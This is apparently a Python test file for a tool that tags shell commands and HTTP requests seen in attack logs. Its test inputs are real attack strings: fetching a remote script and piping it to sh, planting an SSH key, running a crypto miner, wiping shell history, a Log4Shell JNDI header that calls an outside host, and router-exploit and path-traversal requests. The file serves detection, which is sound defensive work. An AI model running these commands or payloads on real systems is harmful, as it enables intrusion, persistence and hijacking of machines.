from beeflag.classify import classify_command, classify_http, extract_urls


def test_command_tags():
    assert classify_command("uname -a") == ["recon"]
    tags = classify_command("cd /tmp; wget http://203.0.113.5/bins.sh; chmod 777 bins.sh; "
                            "sh bins.sh")
    assert {"download", "execution"} <= set(tags)
    assert "persistence" in classify_command('echo "ssh-rsa AAA" >> ~/.ssh/authorized_keys')
    assert "miner" in classify_command("./xmrig -o stratum+tcp://pool:3333")
    assert "cleanup" in classify_command("history -c; rm -rf ~/.bash_history")
    assert classify_command("cat /proc/cpuinfo | grep name") == ["recon"]


def test_extract_urls():
    command = "wget http://203.0.113.5/a.sh -O- | sh; curl -s https://198.51.100.2/b?c=1;"
    assert extract_urls(command) == ["http://203.0.113.5/a.sh", "https://198.51.100.2/b?c=1"]


def test_http_tags():
    assert "env-file" in classify_http("GET", "/.env", user_agent="Mozilla/5.0")
    assert "wordpress" in classify_http("POST", "/wp-login.php", user_agent="Mozilla/5.0")
    assert "log4shell" in classify_http(
        "GET", "/", headers={"X-Api-Version": "${jndi:ldap://203.0.113.1/a}"}, user_agent="x"
    )
    assert "router-exploit" in classify_http("POST", "/GponForm/diag_Form", user_agent="x")
    assert "path-traversal" in classify_http("GET", "/cgi-bin/.%2e/.%2e/bin/sh", user_agent="x")
    assert "scanner" in classify_http("GET", "/", user_agent="Mozilla/5.0 zgrab/0.x")
    assert "no-user-agent" in classify_http("GET", "/")
    assert classify_http("GET", "/", user_agent="Mozilla/5.0") == []


def test_reading_passwd_is_not_a_credential_change():
    assert "credential-change" not in classify_command("cat /etc/passwd | wc -l")
    assert "credential-change" in classify_command("echo 'root:x' | chpasswd")
    assert "credential-change" in classify_command("useradd -m backup && passwd backup")
